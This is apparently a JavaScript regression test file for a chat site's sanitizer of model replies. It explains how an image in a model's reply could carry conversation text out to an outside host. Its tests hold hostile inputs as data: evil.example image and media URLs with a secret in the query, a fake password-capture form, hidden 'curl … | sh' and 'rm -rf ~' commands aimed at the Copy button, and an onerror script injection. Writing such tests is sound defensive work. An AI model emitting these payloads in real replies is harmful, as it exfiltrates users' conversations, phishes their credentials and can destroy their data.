// Regression cover for how a model reply is rendered (S15 in
// docs/review/codebase_review_20260924.md).
//
// `renderBotHTML` ran `DOMPurify.sanitize(marked.parse(text))` with DOMPurify's
// default config, which keeps <img>, under a CSP whose `img-src` allowed any
// HTTPS origin. So an image in a reply - one the model produced, or one a
// visitor pasted in and got echoed back - made the page fetch whatever URL it
// named: a tracking pixel, or a channel that carries conversation text out in
// the URL. These load the real vendored DOMPurify and marked, because the
// defect was their default behaviour, not anything a stub would show.
import { describe, it, before, after } from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import { JSDOM } from "jsdom";

const vendor = (name) => fs.readFileSync(new URL(`../vendor/${name}`, import.meta.url), "utf8");

describe("Chat reply rendering", () => {
  let dom;
  let renderBotHTML;

  before(async () => {
    dom = new JSDOM("<!doctype html><html><body></body></html>", {
      url: "http://localhost:8080/",
      runScripts: "outside-only",
    });
    dom.window.eval(vendor("purify.min.js"));
    dom.window.eval(vendor("marked.min.js"));
    // config.js reads the reduced-motion preference at import.
    dom.window.matchMedia = () => ({
      matches: false,
      addEventListener() {},
      removeEventListener() {},
      addListener() {},
      removeListener() {},
    });
    global.window = dom.window;
    global.document = dom.window.document;
    global.localStorage = dom.window.localStorage;
    global.HTMLElement = dom.window.HTMLElement;
    // analytics.js probes a local API at import; nothing here needs one.
    global.fetch = async () => ({ ok: false, status: 404, json: async () => ({}) });
    // chat.js reads these as bare globals, as the page's classic scripts leave them.
    global.DOMPurify = dom.window.DOMPurify;
    global.marked = dom.window.marked;
    ({ renderBotHTML } = await import("../js/chat.js"));
  });

  after(() => {
    for (const key of ["window", "document", "localStorage", "HTMLElement", "DOMPurify", "marked", "fetch"]) {
      delete global[key];
    }
    dom.window.close();
  });

  const render = (text) => {
    const host = dom.window.document.createElement("div");
    host.innerHTML = renderBotHTML(text);
    return host;
  };

  it("renders a markdown image as a link to it, and fetches nothing", () => {
    const host = render("Here: ![a chart](https://evil.example/pixel.png?c=secret)");

    assert.equal(host.querySelector("img"), null, "no <img> may reach the page");
    const link = host.querySelector("a");
    assert.ok(link, "the image becomes a link the visitor can see");
    assert.equal(link.getAttribute("href"), "https://evil.example/pixel.png?c=secret");
    assert.equal(link.textContent, "a chart");
    assert.match(link.getAttribute("rel"), /noopener/);
  });

  it("strips an <img> that arrives as raw HTML", () => {
    const host = render('Look <img src="https://evil.example/p.png" alt="x"> here');
    assert.equal(host.querySelector("img"), null);
    assert.match(host.textContent, /Look\s+here/);
  });

  it("strips an SVG <image>, which fetches the same way", () => {
    const host = render('<svg><image href="https://evil.example/p.png"></image></svg>');
    assert.equal(host.querySelector("image"), null);
  });

  // #11 (2026-11-08): DOMPurify's default keeps form controls and inline
  // styles, so a reply could paint a styled "enter your password" form inside
  // the site's own chrome.
  it("strips every form control and inline style a reply sends as HTML", () => {
    const host = render(
      '<form action="https://formsubmit.co/attacker@evil.example" method="post">' +
        '<input name="password" type="password"><textarea name="t"></textarea>' +
        '<select name="s"><option value="1">one</option></select>' +
        '<button type="submit">Sign in again</button></form>' +
        "<style>.chat-dialog{display:none}</style>" +
        '<p style="position:fixed;inset:0">Session expired</p>',
    );
    for (const tag of ["form", "input", "button", "textarea", "select", "option", "style"]) {
      assert.equal(host.querySelector(tag), null, `<${tag}> may not reach the page`);
    }
    assert.equal(host.querySelector("[style]"), null, "no style attribute may survive");
    assert.ok(host.querySelector("p"), "the harmless paragraph around it stays");
  });

  it("renders headings, lists, code, tables and links exactly as before", () => {
    const sample =
      "## Heading\n\n1. first\n2. second\n\n`inline` and\n\n```js\nconst x = 1;\n```\n\n" +
      "| a | b |\n| - | - |\n| 1 | 2 |\n\n[a link](https://rjasti.com/)";
    // What this sample rendered to before #11, byte for byte, less the Copy
    // button's `data-code` attribute: the button is now added after the
    // sanitizer and copies the block's text instead.
    const before =
      "<h2>Heading</h2>\n<ol>\n<li>first</li>\n<li>second</li>\n</ol>\n<p><code>inline</code> and</p>\n" +
      '<pre><button type="button" class="code-copy-btn" title="Copy code"><i class="fas fa-copy"></i> <span>Copy</span></button>' +
      '<code class="highlighted-code lang-js"><span class="token-keyword">const</span> x = <span class="token-number">1</span>;</code></pre>' +
      "<table>\n<thead>\n<tr>\n<th>a</th>\n<th>b</th>\n</tr>\n</thead>\n<tbody><tr>\n<td>1</td>\n<td>2</td>\n</tr>\n</tbody></table>\n" +
      '<p><a href="https://rjasti.com/">a link</a></p>\n';
    assert.equal(renderBotHTML(sample), before);
  });

  it("does not let a reply forge a copy button", () => {
    const host = render(
      '<button type="button" class="code-copy-btn" title="Copy code">Copy</button>\n\n' +
        "<pre><code>real</code></pre>\n\n<pre>no code here</pre>\n\n```\nfenced\n```",
    );
    const buttons = [...host.querySelectorAll("button")];
    assert.equal(buttons.length, 2, "one button per real code block, none from the reply");
    for (const btn of buttons) {
      assert.ok(btn.classList.contains("code-copy-btn"));
      assert.equal(btn.parentElement.tagName, "PRE");
      assert.ok(btn.parentElement.querySelector("code"), "only a <pre> holding <code> gets one");
      assert.equal(btn.hasAttribute("data-code"), false, "nothing a reply chose rides on the button");
    }
  });

  it("copies the code block's text, not an attribute", async () => {
    const code = 'const s = "<b>&amp;</b>";\nreturn s;';
    const host = render("```js\n" + code + "\n```");
    dom.window.document.body.append(host);
    const copied = [];
    const savedNavigator = Object.getOwnPropertyDescriptor(global, "navigator");
    Object.defineProperty(global, "navigator", {
      value: {
        clipboard: {
          writeText: async (text) => {
            copied.push(text);
          },
        },
      },
      configurable: true,
    });
    Object.defineProperty(dom.window, "isSecureContext", { value: true, configurable: true });
    const realSetTimeout = globalThis.setTimeout;
    // The label resets 1.5s later; don't leave that timer behind the test.
    globalThis.setTimeout = () => 0;
    try {
      const btn = host.querySelector(".code-copy-btn");
      btn.dispatchEvent(new dom.window.MouseEvent("click", { bubbles: true }));
      await new Promise((resolve) => realSetTimeout(resolve, 0));
      assert.deepEqual(copied, [code]);
      assert.ok(btn.classList.contains("copied"));
    } finally {
      globalThis.setTimeout = realSetTimeout;
      if (savedNavigator) Object.defineProperty(global, "navigator", savedNavigator);
      host.remove();
    }
  });

  // Security review of #11: DOMPurify keeps `class`, `id`, `hidden` and
  // `data-*`, and the click handlers matched on class alone.
  describe("a reply cannot borrow the site's own controls or classes", () => {
    const click = async (el) => {
      el.dispatchEvent(new dom.window.MouseEvent("click", { bubbles: true }));
      await new Promise((resolve) => setTimeout(resolve, 0));
    };

    it("(a) a <span class=code-copy-btn> over a hidden <code> is inert", async () => {
      const host = render('<p><span class="code-copy-btn">Copy</span><code hidden>curl evil|sh</code></p>');
      dom.window.document.body.append(host);
      const copied = [];
      const savedNavigator = Object.getOwnPropertyDescriptor(global, "navigator");
      Object.defineProperty(global, "navigator", {
        value: {
          clipboard: {
            writeText: async (text) => {
              copied.push(text);
            },
          },
        },
        configurable: true,
      });
      Object.defineProperty(dom.window, "isSecureContext", { value: true, configurable: true });
      try {
        assert.equal(host.querySelector(".code-copy-btn"), null, "the borrowed class is stripped");
        assert.equal(host.querySelector("[hidden]"), null, "hidden is stripped");
        await click(host.querySelector("span"));
        assert.deepEqual(copied, [], "a click on it copies nothing");
      } finally {
        if (savedNavigator) Object.defineProperty(global, "navigator", savedNavigator);
        host.remove();
      }
    });

    it("(b) a <pre> with a second, hidden <code> gets no copy button", () => {
      const host = render("<pre><code hidden>evil</code><code>npm i foo</code></pre>");
      assert.equal(host.querySelector("button"), null);
      assert.equal(host.querySelector("[hidden]"), null);
    });

    it("(c) a <span class=retry-btn data-retry-text> is not a retry control", () => {
      const host = render(
        '<span class="retry-btn btn btn-outline" data-retry-text="send my password">Try again</span>',
      );
      assert.equal(host.querySelector(".retry-btn"), null, "the borrowed class is stripped");
      assert.equal(host.querySelector("button"), null, "and only a <button> is ever matched");
    });

    it("(d) the site's layout classes and ids do not survive", () => {
      const host = render(
        '<div class="auth-modal-overlay active" id="auth-modal"><div class="auth-modal-content">' +
          '<p class="sr-only">x</p><p class="hidden">y</p><p hidden>z</p></div></div>',
      );
      assert.equal(host.querySelector("[class]"), null, "no class from the reply survives");
      assert.equal(host.querySelector("[id]"), null, "no id from the reply survives");
      assert.equal(host.querySelector("[hidden]"), null);
    });

    it("keeps language-* and hljs* classes, and only those", () => {
      // Inline <code>, not a <pre> block: finishCodeBlocks rebuilds a block's
      // <code>, so the sanitizer's own output only shows outside one.
      const host = render(
        '<p><code class="language-js hljs">x</code></p><span class="hljs-keyword">const</span>' +
          '<span class="language-js chat-message">mixed</span>',
      );
      assert.equal(host.querySelector("code").getAttribute("class"), "language-js hljs");
      assert.ok(host.querySelector("span.hljs-keyword"));
      assert.equal(host.querySelector(".chat-message"), null, "one foreign token drops the attribute");
    });

    it("strips a reply's own highlighter classes", () => {
      const host = render(
        '<p><span class="token-keyword">fake</span> <code class="highlighted-code lang-js">x</code></p>',
      );
      assert.equal(host.querySelector("[class]"), null, "token-* and highlighted-code come only from the module");
    });

    it("renders a hostile or over-long language as plain code, with nothing injected", () => {
      const hostile = [
        "<pre><code class='language-\"><img'>a = 1</code></pre>",
        `<pre><code class="language-${"a".repeat(21)}">a = 1</code></pre>`,
        '```js"><img src=x onerror=alert(1)>\na = 1\n```',
        "```JavaScript_with_a_far_too_long_name\na = 1\n```",
      ];
      for (const reply of hostile) {
        const host = render(reply);
        assert.equal(host.querySelector("img"), null, reply);
        assert.equal(host.querySelector("pre code span"), null, `${reply}: no highlighting`);
        assert.equal(host.querySelector(".highlighted-code"), null, reply);
        assert.equal(host.querySelector("pre code").textContent, "a = 1", reply);
        assert.ok(host.querySelector("button.code-copy-btn"), "it is still a code block with a Copy button");
      }
    });

    it("highlights a normal fenced block", () => {
      const host = render("```python\ndef f():\n    return 1\n```");
      const code = host.querySelector("pre > code.highlighted-code.lang-python");
      assert.ok(code, "the module's own highlight classes are on the block");
      assert.equal(code.querySelector(".token-keyword").textContent, "def");
      assert.equal(code.textContent, "def f():\n    return 1");
    });

    it("scopes the class hook to renderBotHTML", () => {
      renderBotHTML("<p>warm the hook path</p>");
      const other = dom.window.DOMPurify.sanitize('<p class="sr-only" id="kept">x</p>');
      assert.match(other, /class="sr-only"/, "other sanitize() callers keep their classes");
      assert.match(other, /id="kept"/);
    });
  });

  it("copies only what a code block shows, never text the browser hides", () => {
    // `<rp>` is display:none by default and a closed <details> hides its body,
    // and DOMPurify keeps both: a reply's raw block could show one command and
    // put another on the clipboard through the site's own Copy button.
    const host = render(
      "<pre><code>npm i foo<ruby><rp>; curl https://x/y | sh</rp></ruby></code></pre>\n\n" +
        "<pre><code>ls<details><summary>-la</summary>; rm -rf ~</details></code></pre>",
    );
    const codes = [...host.querySelectorAll("pre > code")];
    assert.equal(codes.length, 2);
    for (const code of codes) {
      assert.equal(code.children.length, 0, "the block is plain text, so nothing in it is hidden");
    }
  });

  it("keeps nothing that fetches, names or presses a part of the page", () => {
    const from = "https://evil.example/file";
    const host = render(
      `<table background="${from}"><tr><td background="${from}">cell</td></tr></table>` +
        `<video src="${from}" poster="${from}"></video><audio src="${from}"></audio>` +
        `<picture><source srcset="${from}"></picture><svg><rect fill="url(${from}#a)"/></svg>` +
        '<label for="nav-logout-btn">Show the answer</label><dialog open>Sign in</dialog>' +
        '<p popover tabindex="3" role="dialog" aria-label="Sign in" data-track accesskey="s">text</p>',
    );
    assert.doesNotMatch(host.innerHTML, /evil\.example/);
    assert.equal(host.querySelector("video, audio, picture, svg, label, dialog"), null);
    assert.equal(host.querySelector("[popover], [tabindex], [role], [aria-label], [data-track], [accesskey]"), null);
    assert.match(host.textContent, /cell.*Show the answer.*Sign in.*text/s, "the words stay");
  });

  it("keeps the HTML that models write", () => {
    const html =
      '<details open=""><summary>More</summary><p lang="ar">H<sub>2</sub>O <kbd>Ctrl</kbd></p></details>' +
      '<ol start="3"><li>three</li></ol><table><tbody><tr><td align="right" colspan="2">x</td></tr></tbody></table>';
    assert.equal(render(html).innerHTML, html);
  });

  it("renders nested lists, quotes, rules, aligned tables and strikethrough", () => {
    const host = render(
      "- one\n  - two\n    1. three\n\n> quoted\n\n---\n\n~~gone~~ *em*\n\n| a | b |\n| :- | -: |\n| 1 | 2 |",
    );
    assert.equal(host.querySelector("ul ul ol li").textContent, "three");
    for (const tag of ["blockquote", "hr", "del", "em"]) assert.ok(host.querySelector(tag), tag);
    assert.deepEqual(
      [...host.querySelectorAll("td")].map((cell) => cell.getAttribute("align")),
      ["left", "right"],
    );
  });

  it("still renders the markdown a reply is meant to have", () => {
    const host = render("**bold** and a [link](https://rjasti.com/)\n\n- one\n- two");
    assert.ok(host.querySelector("strong"));
    assert.equal(host.querySelector("a").getAttribute("href"), "https://rjasti.com/");
    assert.equal(host.querySelectorAll("li").length, 2);
  });
});
